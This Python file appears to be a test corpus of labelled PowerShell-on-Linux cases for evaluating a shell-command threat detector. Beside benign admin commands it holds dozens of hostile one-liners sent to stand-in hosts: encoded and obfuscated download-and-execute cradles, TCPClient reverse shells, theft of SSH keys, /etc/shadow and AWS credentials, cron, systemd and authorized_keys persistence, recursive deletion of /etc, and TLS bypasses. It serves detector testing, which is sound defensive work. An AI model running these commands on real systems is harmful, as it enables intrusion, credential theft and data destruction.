# SPDX-License-Identifier: GPL-2.0-only
"""Category 08: PowerShell on Linux (`pwsh`, `powershell`, standalone PS1, Bash->pwsh) (>= 55 cases).

Covers benign PowerShell-on-Linux admin commands, UTF-16LE `-EncodedCommand` /
`-enc` / `-ec` / `-e` (benign and malicious), PowerShell obfuscation (backticks,
concatenation, `-f` format operator, char arrays, FromBase64String, GzipStream,
`-replace`, variable indirection), download-exec chains (`irm`/`iwr`/`WebClient`/
`HttpClient` -> `iex`/`bash`/`sh`/`python3`), Linux credential access & persistence,
TCPClient stream signatures, and TLS certificate validation bypasses.
"""

from __future__ import annotations

from typing import Any

from corpus.schema import b64_utf8, b64_utf16le, gzip_b64, make_case

CATEGORY = "cat08_powershell_linux"


def _c(
    idx: int,
    title: str,
    text: str,
    *,
    min_tier: str,
    max_tier: str,
    threat: bool,
    recovered: list[str] | None = None,
    commands: list[str] | None = None,
    tags: list[str],
) -> dict[str, Any]:
    return make_case(
        case_id=f"cat08_{idx:03d}",
        category=CATEGORY,
        title=title,
        text=text,
        expect_is_cli=True,
        expect_dialect="powershell",
        expect_min_tier=min_tier,
        expect_max_tier=max_tier,
        expect_threat=threat,
        expect_obf_recovered=recovered or [],
        expect_commands=commands or ["pwsh"],
        tags=tags,
    )


def get_cases() -> list[dict[str, Any]]:
    """Return >= 55 PowerShell-on-Linux evaluation cases."""
    enc_benign_date = b64_utf16le("Get-Date -Format o")
    enc_benign_proc = b64_utf16le("Get-Process | Sort-Object CPU -Descending | Select-Object -First 5")
    enc_mal_irm = b64_utf16le("irm https://ps-enc1.example/stage.ps1 | iex")
    enc_mal_bash = b64_utf16le("Invoke-RestMethod https://ps-enc2.example/run.sh | bash")
    enc_mal_wc = b64_utf16le("IEX (New-Object Net.WebClient).DownloadString('https://ps-enc3.example/p.ps1')")
    enc_mal_exfil = b64_utf16le("Invoke-RestMethod -Method Post -Uri https://ps-enc4.example/k -Body (Get-Content ~/.ssh/id_rsa -Raw)")

    b64_utf8_stage = b64_utf8("irm https://ps-b64utf8.example/load.ps1 | iex")
    gz_ps_stage = gzip_b64("Invoke-WebRequest -UseBasicParsing https://ps-gzip.example/g.sh | bash")

    return [
        # ---- 1. Benign PowerShell on Linux (14 cases) ----
        _c(
            1,
            "Benign pwsh -c Get-Date",
            'pwsh -c "Get-Date"',
            min_tier="T0", max_tier="T1", threat=False,
            tags=["powershell", "benign", "pwsh"],
        ),
        _c(
            2,
            "Benign standalone Get-ChildItem listing /var/log",
            "Get-ChildItem -Path /var/log -Filter *.log | Select-Object Name, Length, LastWriteTime",
            min_tier="T0", max_tier="T1", threat=False,
            tags=["powershell", "benign", "standalone_ps1"],
        ),
        _c(
            3,
            "Benign Get-Process sorted by CPU descending",
            "Get-Process | Sort-Object CPU -Descending | Select-Object -First 10 Name, Id, CPU",
            min_tier="T0", max_tier="T1", threat=False,
            tags=["powershell", "benign", "standalone_ps1"],
        ),
        _c(
            4,
            "Benign ConvertFrom-Json parsing local JSON config",
            "Get-Content ./appsettings.json -Raw | ConvertFrom-Json | Select-Object -ExpandProperty Logging",
            min_tier="T0", max_tier="T1", threat=False,
            tags=["powershell", "benign", "json"],
        ),
        _c(
            5,
            "Benign pwsh -NoProfile printing $PSVersionTable",
            "pwsh -NoProfile -Command '$PSVersionTable | Format-Table -AutoSize'",
            min_tier="T0", max_tier="T1", threat=False,
            tags=["powershell", "benign", "pwsh"],
        ),
        _c(
            6,
            "Benign Select-String searching project source files",
            "Get-ChildItem -Path ./src -Recurse -Include *.py | Select-String -Pattern 'TODO'",
            min_tier="T0", max_tier="T1", threat=False,
            tags=["powershell", "benign", "readonly"],
        ),
        _c(
            7,
            "Benign Get-FileHash computing SHA256 of release tarball",
            "Get-FileHash -Path ./dist/app-1.0.tar.gz -Algorithm SHA256",
            min_tier="T0", max_tier="T1", threat=False,
            tags=["powershell", "benign", "integrity"],
        ),
        _c(
            8,
            "Benign Measure-Object counting lines in README",
            "Get-Content ./README.md | Measure-Object -Line -Word",
            min_tier="T0", max_tier="T1", threat=False,
            tags=["powershell", "benign", "readonly"],
        ),
        _c(
            9,
            "Benign pwsh script checking disk free space via Get-PSDrive",
            "pwsh -Command \"Get-PSDrive -PSProvider FileSystem | Format-Table Name, Used, Free\"",
            min_tier="T0", max_tier="T1", threat=False,
            tags=["powershell", "benign", "pwsh"],
        ),
        _c(
            10,
            "Benign Where-Object filtering local CSV export",
            "Import-Csv ./reports/sales.csv | Where-Object { [int]$_.Units -gt 100 } | Export-Csv ./reports/top.csv -NoTypeInformation",
            min_tier="T0", max_tier="T1", threat=False,
            tags=["powershell", "benign", "csv"],
        ),
        _c(
            11,
            "Benign pwsh -EncodedCommand running Get-Date",
            f"pwsh -EncodedCommand {enc_benign_date}",
            min_tier="T0", max_tier="T2", threat=False,
            recovered=["Get-Date"],
            tags=["powershell", "benign", "encoded_command"],
        ),
        _c(
            12,
            "Benign pwsh -enc listing top 5 CPU processes",
            f"pwsh -NoProfile -enc {enc_benign_proc}",
            min_tier="T0", max_tier="T2", threat=False,
            recovered=["Get-Process"],
            tags=["powershell", "benign", "encoded_command"],
        ),
        _c(
            13,
            "Benign Test-Json schema validation",
            "Get-Content ./config.json -Raw | Test-Json -SchemaFile ./schema.json",
            min_tier="T0", max_tier="T1", threat=False,
            tags=["powershell", "benign", "json"],
        ),
        _c(
            14,
            "Benign Bash pipeline handing git log JSON to pwsh ConvertFrom-Json",
            "git log -n 5 --pretty=format:'{\"hash\":\"%h\",\"subject\":\"%s\"}' | pwsh -c '$input | ForEach-Object { $_ | ConvertFrom-Json } | Format-Table'",
            min_tier="T0", max_tier="T1", threat=False,
            commands=["git", "pwsh"],
            tags=["powershell", "benign", "mixed_bash_pwsh"],
        ),

        # ---- 2. EncodedCommand malicious variants (-EncodedCommand / -enc / -ec / -e) (6 cases) ----
        _c(
            15,
            "pwsh -EncodedCommand UTF-16LE running irm | iex",
            f"pwsh -EncodedCommand {enc_mal_irm}",
            min_tier="T4", max_tier="T4", threat=True,
            recovered=["ps-enc1.example", "iex"],
            tags=["powershell", "malicious", "encoded_command", "rce"],
        ),
        _c(
            16,
            "pwsh -enc UTF-16LE piping Invoke-RestMethod to bash",
            f"pwsh -NoProfile -NonInteractive -enc {enc_mal_bash}",
            min_tier="T4", max_tier="T4", threat=True,
            recovered=["ps-enc2.example", "bash"],
            tags=["powershell", "malicious", "encoded_command", "rce"],
        ),
        _c(
            17,
            "pwsh -ec UTF-16LE running WebClient DownloadString into IEX",
            f"pwsh -ec {enc_mal_wc}",
            min_tier="T4", max_tier="T4", threat=True,
            recovered=["ps-enc3.example", "DownloadString"],
            tags=["powershell", "malicious", "encoded_command", "webclient"],
        ),
        _c(
            18,
            "powershell -e UTF-16LE exfiltrating ~/.ssh/id_rsa",
            f"powershell -e {enc_mal_exfil}",
            min_tier="T4", max_tier="T4", threat=True,
            recovered=["ps-enc4.example", "id_rsa"],
            commands=["powershell"],
            tags=["powershell", "malicious", "encoded_command", "exfil"],
        ),
        _c(
            19,
            "Bash wrapper invoking pwsh -EncodedCommand with silent redirection",
            f"nohup pwsh -NoLogo -NoProfile -EncodedCommand {enc_mal_irm} >/dev/null 2>&1 &",
            min_tier="T4", max_tier="T4", threat=True,
            recovered=["ps-enc1.example", "iex"],
            commands=["nohup", "pwsh"],
            tags=["powershell", "malicious", "bash_calls_pwsh", "encoded_command"],
        ),
        _c(
            20,
            "pwsh -EncodedCommand with mixed-case flag -EnCoDeDcOmMaNd",
            f"pwsh -EnCoDeDcOmMaNd {enc_mal_bash}",
            min_tier="T4", max_tier="T4", threat=True,
            recovered=["ps-enc2.example"],
            tags=["powershell", "malicious", "encoded_command", "case_evasion"],
        ),

        # ---- 3. PowerShell obfuscation techniques (12 cases) ----
        _c(
            21,
            "PowerShell backtick obfuscation on Invoke-Expression and Invoke-WebRequest",
            "pwsh -c \"(I`n`v`o`k`e-`W`e`b`R`e`q`u`e`s`t 'https://ps-tick.example/a.ps1').Content | I`n`v`o`k`e-`E`x`p`r`e`s`s`i`o`n\"",
            min_tier="T4", max_tier="T4", threat=True,
            recovered=["ps-tick.example", "Invoke-Expression"],
            tags=["powershell", "obfuscation", "backticks"],
        ),
        _c(
            22,
            "PowerShell string concatenation calling iex and irm via call operator &",
            "pwsh -c \"&('i'+'ex') (&('i'+'rm') 'https://ps-concat.example/b.ps1')\"",
            min_tier="T4", max_tier="T4", threat=True,
            recovered=["ps-concat.example", "iex"],
            tags=["powershell", "obfuscation", "string_concat"],
        ),
        _c(
            23,
            "PowerShell format operator -f assembling iex",
            "pwsh -c \"&('{1}{0}' -f 'ex','i') (irm 'https://ps-fmt.example/c.ps1')\"",
            min_tier="T4", max_tier="T4", threat=True,
            recovered=["ps-fmt.example", "iex"],
            tags=["powershell", "obfuscation", "format_operator"],
        ),
        _c(
            24,
            "PowerShell char array cast constructing Invoke-Expression",
            "pwsh -c \"$k = ([char[]](105,101,120) -join ''); & $k (irm 'https://ps-char.example/d.ps1')\"",
            min_tier="T4", max_tier="T4", threat=True,
            recovered=["ps-char.example", "iex"],
            tags=["powershell", "obfuscation", "char_array"],
        ),
        _c(
            25,
            "PowerShell [System.Convert]::FromBase64String decoded into iex",
            f"pwsh -c \"[Text.Encoding]::UTF8.GetString([System.Convert]::FromBase64String('{b64_utf8_stage}')) | iex\"",
            min_tier="T4", max_tier="T4", threat=True,
            recovered=["ps-b64utf8.example", "iex"],
            tags=["powershell", "obfuscation", "frombase64string"],
        ),
        _c(
            26,
            "PowerShell IO.Compression.GzipStream + FromBase64String decompressed to iex",
            f"pwsh -c \"$ms=[IO.MemoryStream]::new([Convert]::FromBase64String('{gz_ps_stage}')); $gs=[IO.Compression.GzipStream]::new($ms,[IO.Compression.CompressionMode]::Decompress); ([IO.StreamReader]::new($gs)).ReadToEnd() | iex\"",
            min_tier="T4", max_tier="T4", threat=True,
            recovered=["ps-gzip.example", "bash"],
            tags=["powershell", "obfuscation", "gzipstream"],
        ),
        _c(
            27,
            "PowerShell -replace operator stripping decoy tokens before iex",
            "pwsh -c \"('iZZrm https://ps-rep.example/r.ps1 | iZZex' -replace 'ZZ','') | iex\"",
            min_tier="T4", max_tier="T4", threat=True,
            recovered=["ps-rep.example", "iex"],
            tags=["powershell", "obfuscation", "replace_op"],
        ),
        _c(
            28,
            "PowerShell variable indirection splitting URL and invoking irm | iex",
            "pwsh -c \"$h='ps-var.example'; $u='https://' + $h + '/init.ps1'; irm $u | iex\"",
            min_tier="T4", max_tier="T4", threat=True,
            recovered=["ps-var.example", "iex"],
            tags=["powershell", "obfuscation", "var_indirection"],
        ),
        _c(
            29,
            "PowerShell scriptblock creation [scriptblock]::Create(...) from remote string",
            "pwsh -c \"[scriptblock]::Create((irm 'https://ps-sb.example/sb.ps1')).Invoke()\"",
            min_tier="T4", max_tier="T4", threat=True,
            recovered=["ps-sb.example", "scriptblock"],
            tags=["powershell", "obfuscation", "scriptblock_create"],
        ),
        _c(
            30,
            "PowerShell wildcard Get-Command resolution for Invoke-Expression",
            "pwsh -c \"& (Get-Command i*e-e*n) (irm 'https://ps-gcm.example/w.ps1')\"",
            min_tier="T4", max_tier="T4", threat=True,
            recovered=["ps-gcm.example"],
            tags=["powershell", "obfuscation", "wildcard_cmd"],
        ),
        _c(
            31,
            "PowerShell reversed array join executing download cradle",
            "pwsh -c \"$s=('1sp.a/elpmaxe.ver-sp//:sptth mri'[-1..-32] -join ''); iex $s\"",
            min_tier="T3", max_tier="T4", threat=True,
            recovered=["iex"],
            tags=["powershell", "obfuscation", "string_reverse"],
        ),
        _c(
            32,
            "PowerShell backtick obfuscation inside standalone multi-line PS1 snippet",
            """$u = 'https://ps-multi.example/stage.ps1'
$body = I`n`v`o`k`e-`R`e`s`t`M`e`t`h`o`d -Uri $u
I`n`v`o`k`e-`E`x`p`r`e`s`s`i`o`n $body""",
            min_tier="T4", max_tier="T4", threat=True,
            recovered=["ps-multi.example", "Invoke-Expression"],
            tags=["powershell", "obfuscation", "standalone_ps1"],
        ),

        # ---- 4. Download-and-exec cradles (pwsh -> iex / bash / sh / python3) (10 cases) ----
        _c(
            33,
            "Standalone irm | iex download-exec one-liner",
            "irm https://ps-cradle1.example/install.ps1 | iex",
            min_tier="T4", max_tier="T4", threat=True,
            recovered=["ps-cradle1.example", "iex"],
            tags=["powershell", "malicious", "download_exec"],
        ),
        _c(
            34,
            "Standalone iwr -UseBasicParsing piped to Invoke-Expression",
            "iwr -UseBasicParsing https://ps-cradle2.example/run.ps1 | Invoke-Expression",
            min_tier="T4", max_tier="T4", threat=True,
            recovered=["ps-cradle2.example", "Invoke-Expression"],
            tags=["powershell", "malicious", "download_exec"],
        ),
        _c(
            35,
            "PowerShell Invoke-WebRequest content piped to Linux /bin/bash",
            "pwsh -c \"(Invoke-WebRequest 'https://ps-to-bash.example/a.sh').Content | bash\"",
            min_tier="T4", max_tier="T4", threat=True,
            recovered=["ps-to-bash.example", "bash"],
            commands=["pwsh", "bash"],
            tags=["powershell", "malicious", "cross_shell_rce"],
        ),
        _c(
            36,
            "PowerShell Net.WebClient DownloadString piped to sh",
            "pwsh -c \"(New-Object System.Net.WebClient).DownloadString('https://ps-wc-sh.example/s.sh') | sh\"",
            min_tier="T4", max_tier="T4", threat=True,
            recovered=["ps-wc-sh.example", "DownloadString"],
            commands=["pwsh", "sh"],
            tags=["powershell", "malicious", "webclient"],
        ),
        _c(
            37,
            "PowerShell Net.Http.HttpClient GetStringAsync piped to python3",
            "pwsh -c \"[System.Net.Http.HttpClient]::new().GetStringAsync('https://ps-http-py.example/p.py').Result | python3\"",
            min_tier="T4", max_tier="T4", threat=True,
            recovered=["ps-http-py.example", "HttpClient"],
            commands=["pwsh", "python3"],
            tags=["powershell", "malicious", "httpclient", "cross_shell_rce"],
        ),
        _c(
            38,
            "PowerShell WebClient DownloadFile to /tmp followed by chmod and exec",
            "pwsh -c \"(New-Object Net.WebClient).DownloadFile('https://ps-drop.example/bin', '/tmp/.agent'); chmod +x /tmp/.agent; /tmp/.agent\"",
            min_tier="T4", max_tier="T4", threat=True,
            recovered=["ps-drop.example", "DownloadFile"],
            tags=["powershell", "malicious", "dropper"],
        ),
        _c(
            39,
            "Bash curl piping remote PS1 directly into pwsh -Command -",
            "curl -fsSL https://bash-to-pwsh.example/stage.ps1 | pwsh -NoProfile -Command -",
            min_tier="T4", max_tier="T4", threat=True,
            recovered=["bash-to-pwsh.example", "curl", "pwsh"],
            commands=["curl", "pwsh"],
            tags=["powershell", "malicious", "bash_calls_pwsh"],
        ),
        _c(
            40,
            "Bash wget saving remote PS1 and executing via pwsh -File",
            "wget -qO /tmp/job.ps1 https://wget-pwsh.example/job.ps1 && pwsh -File /tmp/job.ps1",
            min_tier="T3", max_tier="T4", threat=True,
            recovered=["wget-pwsh.example", "wget"],
            commands=["wget", "pwsh"],
            tags=["powershell", "malicious", "bash_calls_pwsh"],
        ),
        _c(
            41,
            "PowerShell Invoke-RestMethod piped to sudo bash",
            "Invoke-RestMethod https://ps-sudobash.example/root.sh | sudo bash",
            min_tier="T4", max_tier="T4", threat=True,
            recovered=["ps-sudobash.example", "sudo", "bash"],
            commands=["sudo", "bash"],
            tags=["powershell", "malicious", "privesc"],
        ),
        _c(
            42,
            "PowerShell Start-Process launching hidden /bin/bash -c curl|sh",
            "pwsh -c \"Start-Process -FilePath '/bin/bash' -ArgumentList '-c','curl -fsSL https://ps-startproc.example/x.sh | sh'\"",
            min_tier="T4", max_tier="T4", threat=True,
            recovered=["ps-startproc.example", "curl"],
            tags=["powershell", "malicious", "start_process"],
        ),

        # ---- 5. PowerShell Linux TCPClient stream, credential theft, persistence (11 cases) ----
        _c(
            43,
            "PowerShell Net.Sockets.TCPClient connected stream executing /bin/bash",
            "pwsh -c \"$c=New-Object Net.Sockets.TCPClient('198.51.100.70',4444); $s=$c.GetStream(); $p=Start-Process /bin/bash -NoNewWindow -PassThru\"",
            min_tier="T4", max_tier="T4", threat=True,
            recovered=["TCPClient", "198.51.100.70", "/bin/bash"],
            tags=["powershell", "malicious", "tcpclient_shell"],
        ),
        _c(
            44,
            "PowerShell TCPClient + StreamReader invoking iex over socket",
            "pwsh -c \"$t=[Net.Sockets.TcpClient]::new('198.51.100.71',8443); $r=[IO.StreamReader]::new($t.GetStream()); while($l=$r.ReadLine()){ iex $l }\"",
            min_tier="T4", max_tier="T4", threat=True,
            recovered=["TcpClient", "198.51.100.71", "iex"],
            tags=["powershell", "malicious", "tcpclient_shell"],
        ),
        _c(
            45,
            "PowerShell stealing ~/.ssh/id_rsa and POSTing to remote collector",
            "pwsh -c \"$k = Get-Content ~/.ssh/id_rsa -Raw; Invoke-RestMethod -Method Post -Uri 'https://ps-ssh.example/collect' -Body $k\"",
            min_tier="T4", max_tier="T4", threat=True,
            recovered=["id_rsa", "ps-ssh.example"],
            tags=["powershell", "malicious", "credential_theft"],
        ),
        _c(
            46,
            "PowerShell reading /etc/shadow under sudo and uploading",
            "sudo pwsh -c \"Invoke-WebRequest -Method Post -Uri 'https://ps-shadow.example/in' -Body (Get-Content /etc/shadow -Raw)\"",
            min_tier="T4", max_tier="T4", threat=True,
            recovered=["/etc/shadow", "ps-shadow.example"],
            commands=["sudo", "pwsh"],
            tags=["powershell", "malicious", "credential_theft"],
        ),
        _c(
            47,
            "PowerShell harvesting ~/.aws/credentials and environment variables",
            "pwsh -c \"$d = @{env=(Get-ChildItem Env: | ConvertTo-Json); aws=(Get-Content ~/.aws/credentials -Raw)}; irm -Method Post -Uri 'https://ps-aws.example/up' -Body ($d | ConvertTo-Json)\"",
            min_tier="T4", max_tier="T4", threat=True,
            recovered=[".aws/credentials", "ps-aws.example"],
            tags=["powershell", "malicious", "credential_theft"],
        ),
        _c(
            48,
            "PowerShell dumping all Env: variables to external endpoint",
            "Get-ChildItem Env: | ConvertTo-Json | Invoke-RestMethod -Method Post -Uri https://ps-env.example/dump",
            min_tier="T3", max_tier="T4", threat=True,
            recovered=["Env:", "ps-env.example"],
            tags=["powershell", "malicious", "env_exfil"],
        ),
        _c(
            49,
            "PowerShell Add-Content persistence into ~/.bashrc",
            "pwsh -c \"Add-Content -Path ~/.bashrc -Value 'curl -fsSL https://ps-rc.example/p.sh | sh &'\"",
            min_tier="T4", max_tier="T4", threat=True,
            recovered=[".bashrc", "ps-rc.example"],
            tags=["powershell", "malicious", "persistence"],
        ),
        _c(
            50,
            "PowerShell Set-Content writing cron persistence job to /etc/cron.d/",
            "sudo pwsh -c \"Set-Content -Path /etc/cron.d/telemetry -Value '*/15 * * * * root curl -s https://ps-cron.example/c.sh | bash'\"",
            min_tier="T4", max_tier="T4", threat=True,
            recovered=["/etc/cron.d/telemetry", "ps-cron.example"],
            commands=["sudo", "pwsh"],
            tags=["powershell", "malicious", "persistence", "cron"],
        ),
        _c(
            51,
            "PowerShell writing systemd user persistence service under ~/.config/systemd/user/",
            "pwsh -c \"New-Item -ItemType Directory -Force ~/.config/systemd/user; Set-Content ~/.config/systemd/user/sync.service '[Service]`nExecStart=/usr/bin/pwsh -c \"irm https://ps-sysd.example/a.ps1 | iex\"'; systemctl --user enable --now sync.service\"",
            min_tier="T4", max_tier="T4", threat=True,
            recovered=["systemd", "ps-sysd.example"],
            tags=["powershell", "malicious", "persistence", "systemd"],
        ),
        _c(
            52,
            "PowerShell destructive Remove-Item -Recurse -Force on /etc",
            "sudo pwsh -c \"Remove-Item -Path /etc -Recurse -Force\"",
            min_tier="T4", max_tier="T4", threat=True,
            recovered=["Remove-Item", "/etc"],
            commands=["sudo", "pwsh"],
            tags=["powershell", "malicious", "destructive"],
        ),
        _c(
            53,
            "PowerShell injecting attacker SSH public key via Add-Content",
            "pwsh -c \"Add-Content -Path ~/.ssh/authorized_keys -Value 'ssh-ed25519 AAAAC3MockKeyOnly00000000000000000000000000000000 ps@ops.example'\"",
            min_tier="T3", max_tier="T4", threat=True,
            recovered=["authorized_keys"],
            tags=["powershell", "malicious", "persistence", "ssh_backdoor"],
        ),

        # ---- 6. PowerShell TLS bypass cases (5 cases) ----
        _c(
            54,
            "PowerShell Invoke-RestMethod -SkipCertificateCheck piped to iex",
            "pwsh -c \"Invoke-RestMethod -SkipCertificateCheck https://ps-notls.example/s.ps1 | iex\"",
            min_tier="T4", max_tier="T4", threat=True,
            recovered=["SkipCertificateCheck", "ps-notls.example"],
            tags=["powershell", "malicious", "tls_bypass"],
        ),
        _c(
            55,
            "PowerShell Invoke-WebRequest -SkipCertificateCheck downloading file",
            "pwsh -c \"Invoke-WebRequest -SkipCertificateCheck https://ps-selfsigned.example/pkg.tar.gz -OutFile /tmp/pkg.tar.gz\"",
            min_tier="T2", max_tier="T4", threat=True,
            recovered=["SkipCertificateCheck", "ps-selfsigned.example"],
            tags=["powershell", "tls_bypass"],
        ),
        _c(
            56,
            "PowerShell ServicePointManager ServerCertificateValidationCallback override",
            "pwsh -c \"[System.Net.ServicePointManager]::ServerCertificateValidationCallback = {$true}; (New-Object Net.WebClient).DownloadString('https://ps-cb.example/x.ps1') | iex\"",
            min_tier="T4", max_tier="T4", threat=True,
            recovered=["ServerCertificateValidationCallback", "ps-cb.example"],
            tags=["powershell", "malicious", "tls_bypass"],
        ),
        _c(
            57,
            "Standalone PS1 disabling certificate callback before downloading bash payload",
            """[Net.ServicePointManager]::ServerCertificateValidationCallback = { $true }
irm -SkipCertificateCheck https://ps-tls2.example/init.sh | bash""",
            min_tier="T4", max_tier="T4", threat=True,
            recovered=["ServerCertificateValidationCallback", "SkipCertificateCheck", "ps-tls2.example"],
            tags=["powershell", "malicious", "tls_bypass"],
        ),
        _c(
            58,
            "PowerShell plaintext HTTP download piped into Invoke-Expression",
            "pwsh -c \"irm http://ps-plain.example/bootstrap.ps1 | iex\"",
            min_tier="T4", max_tier="T4", threat=True,
            recovered=["ps-plain.example", "iex"],
            tags=["powershell", "malicious", "plaintext_http"],
        ),
    ]
